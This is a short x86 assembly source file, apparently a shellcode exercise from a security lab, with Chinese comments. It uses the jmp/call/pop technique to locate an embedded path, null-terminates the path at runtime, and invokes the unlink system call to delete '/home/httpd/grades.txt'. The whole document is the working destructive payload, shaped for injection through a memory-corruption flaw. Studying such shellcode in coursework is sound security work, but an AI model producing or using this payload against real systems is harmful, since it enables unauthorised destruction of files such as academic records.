#include <sys/syscall.h>

#define STRING  "/home/httpd/grades.txt"
#define STRLEN  22

.globl main
    .type main, @function

main:
    jmp calladdr

popladdr:
    popl    %ebx                /* ebx = STRING 的地址 */
    xorl    %eax, %eax
    movb    %al, STRLEN(%ebx)   /* 字符串末尾补 \0 */
    movb    $SYS_unlink, %al    /* 系统调用号：unlink */
    int     $0x80

    xorl    %ebx, %ebx
    movl    %ebx, %eax
    inc     %eax                /* SYS_exit = 1 */
    int     $0x80

calladdr:
    call    popladdr
    .ascii  STRING